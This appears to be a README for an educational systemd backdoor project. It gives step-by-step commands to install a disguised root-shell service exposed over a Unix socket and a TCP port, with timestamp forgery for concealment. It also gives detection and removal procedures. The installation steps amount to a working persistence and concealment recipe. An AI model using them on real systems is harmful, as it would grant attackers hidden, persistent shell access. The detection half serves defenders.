# Systemd backdoor

## Disclaimer

This repository is provided for educational purposes only, to be used with explicit authorization

For this repo, we have: systemd persistence, misleading naming, automatic service restart, exposed socket, and interactive shell access

## Overview

The project contains three helper scripts:

1. ```install_backdoor.sh``` to install all the files
2. ```detect_backdoor.sh``` to detect traces left by files, services, sockets, processes, and logs
3. ```remove_backdoor.sh``` to remove the backdoor's files and persistence

The backdoor is made of three components:

- `systemd-user-tty`: Rust binary that listens on `/run/systemd-init.sock` and starts `/bin/bash -i` for each connection
- `files/systemd-user-tty.service`: persistent systemd service that starts the binary and automatically restarts it
- `files/systemd-init.socket` + `files/systemd-init.service`: systemd socket and proxy that expose the Unix socket through `systemd-socket-proxyd`

## Requirements

- Make sure Rust/Cargo and systemd are available
- Be able to run commands as root

## Manual Setup

### 1. Build the Rust binary

```bash
cd systemd-user-tty-build
cargo build --release
cd ..
```

This step compiles the program that creates the Unix socket `/run/systemd-init.sock`. When a connection arrives, the program duplicates the file descriptor to `stdin`, `stdout`, and `stderr`, then starts `/bin/bash -i`

### 2. Copy the binary to `/usr/bin/systemd-user-tty`

```bash
sudo install -m 0755 systemd-user-tty-build/target/release/systemd-user-tty-build /usr/bin/systemd-user-tty
```

This step places the binary in a standard directory for system executables. The name imitates systemd naming conventions

Note: `install` is preferable to `mv` because it keeps the source file in the repository, making the project reusable

### 3. Modify the binary timestamp

```bash
sudo touch -r /etc/passwd /usr/bin/systemd-user-tty
```

This step makes the binary timestamp match `/etc/passwd`. That's a basic concealment technique

### 4. Install the persistent service

```bash
sudo install -m 0644 files/systemd-user-tty.service /usr/lib/systemd/system/systemd-user-tty.service
sudo systemctl daemon-reload
sudo systemctl enable --now systemd-user-tty.service
```

The service starts `/usr/bin/systemd-user-tty`. The `Restart=always` directive restarts the program if it stops, creating persistence

> Enabling the service normally creates a link under the dependencies of `multi-user.target`. That link is an important detection trace

### 5. Install the socket and proxy

```bash
sudo install -m 0644 files/systemd-init.socket /usr/lib/systemd/system/systemd-init.socket
sudo install -m 0644 files/systemd-init.service /usr/lib/systemd/system/systemd-init.service
sudo systemctl daemon-reload
sudo systemctl enable --now systemd-init.socket
```

The systemd socket listens according to the `ListenStream=1` directive. The associated service uses `/lib/systemd/systemd-socket-proxyd` to relay connections to `/run/systemd-init.sock`

> The `systemd-init` name is misleading. The description and comments copy the style of legitimate systemd files

### 6. Check the status

```bash
systemctl status systemd-user-tty.service
systemctl status systemd-init.socket
systemctl cat systemd-user-tty.service
systemctl cat systemd-init.socket
systemctl cat systemd-init.service
```

These commands show whether the units are loaded, active, and where their files come from

## Detection

You can run:

```bash
./scripts/detect_backdoor.sh
```

The script lists local indicators without deleting anything

### Detection Through Systemd Files

```bash
systemctl list-unit-files | grep -E 'systemd-(user-tty|init)'
systemctl status systemd-user-tty.service
systemctl status systemd-init.socket
systemctl cat systemd-user-tty.service
systemctl cat systemd-init.service
systemctl cat systemd-init.socket
```

Goal: identify units with plausible but non-standard names, their exact paths, and their critical directives

Indicators:

- `ExecStart=/usr/bin/systemd-user-tty`
- `Restart=always`
- `ListenStream=1`
- `systemd-socket-proxyd /run/systemd-init.sock`
- files added under `/usr/lib/systemd/system/` without legitimate package ownership

### Detection Through Processes and Sockets

```bash
ps -ef | grep -E 'systemd-user-tty|systemd-socket-proxyd' | grep -v grep
sudo ss -lntup | grep -E ':(1)\b|systemd'
sudo ss -lxap | grep systemd-init.sock
```

Goal: see the persistent process, the systemd proxy, and the Unix socket used by the binary

### Detection Through Package Integrity

On Debian/Ubuntu:

```bash
dpkg -S /usr/bin/systemd-user-tty /usr/lib/systemd/system/systemd-user-tty.service /usr/lib/systemd/system/systemd-init.socket /usr/lib/systemd/system/systemd-init.service
```

On Fedora/RHEL:

```bash
rpm -qf /usr/bin/systemd-user-tty /usr/lib/systemd/system/systemd-user-tty.service /usr/lib/systemd/system/systemd-init.socket /usr/lib/systemd/system/systemd-init.service
```

Goal: verify whether the files belong to an official package
> A system file that belongs to no package deserves investigation

### Detection Through Logs

```bash
journalctl -u systemd-user-tty.service --no-pager
journalctl -u systemd-init.socket --no-pager
journalctl -u systemd-init.service --no-pager
```

Goal: find starts, restarts, failures, and connections associated with the units

### Detection Through Misleading Names

```bash
find /usr/lib/systemd/system /etc/systemd/system -maxdepth 1 -type f -name 'systemd-*' -print
find /usr/bin -maxdepth 1 -type f -name 'systemd-*' -printf '%TY-%Tm-%Td %TH:%TM %p\n'
```

Goal: identify files that imitate systemd but do not match expected binaries and units

## Complete Removal

You can run the cleanup script:

```bash
sudo ./scripts/remove_backdoor.sh
```

The script stops the units, disables them, deletes the added files, reloads systemd, then displays any remaining traces

### Detailed Manual Removal

1. Stop the active entry points

```bash
sudo systemctl stop systemd-init.socket
sudo systemctl stop systemd-init.service
sudo systemctl stop systemd-user-tty.service
```

This step cuts off the exposed socket, the proxy, and the service that keeps the binary running

2. Disable persistence at reboot

```bash
sudo systemctl disable systemd-init.socket
sudo systemctl disable systemd-user-tty.service
```

This step removes the systemd links created by `enable`

3. Temporarily mask the units during cleanup

```bash
sudo systemctl mask systemd-init.socket systemd-init.service systemd-user-tty.service
```

This step prevents accidental restart during the intervention

4. Delete the installed files

```bash
sudo rm -f /usr/bin/systemd-user-tty
sudo rm -f /usr/lib/systemd/system/systemd-user-tty.service
sudo rm -f /usr/lib/systemd/system/systemd-init.socket
sudo rm -f /usr/lib/systemd/system/systemd-init.service
sudo rm -f /run/systemd-init.sock
```

This step removes the binary, systemd units, and temporary Unix socket

5. Remove mask links if systemd created them

```bash
sudo systemctl unmask systemd-init.socket systemd-init.service systemd-user-tty.service
```

This step cleans up any `/etc/systemd/system/*.service -> /dev/null` links created by `mask`

6. Reload systemd and reset failed states

```bash
sudo systemctl daemon-reload
sudo systemctl reset-failed
```

This step forces systemd to forget removed files and old failure states

7. Verify that the backdoor is no longer active

```bash
systemctl status systemd-user-tty.service
systemctl status systemd-init.socket
systemctl status systemd-init.service
ps -ef | grep -E 'systemd-user-tty|systemd-socket-proxyd' | grep -v grep
sudo ss -lntup | grep -E ':(1)\b|systemd'
sudo ss -lxap | grep systemd-init.sock
```

Expected result: the units should no longer be found or should be inactive, no associated process should be running, and `/run/systemd-init.sock` should no longer exist

8. Verify after reboot

```bash
sudo reboot
```

After reboot, run:

```bash
./scripts/detect_backdoor.sh
```

Goal: confirm that persistence has been removed
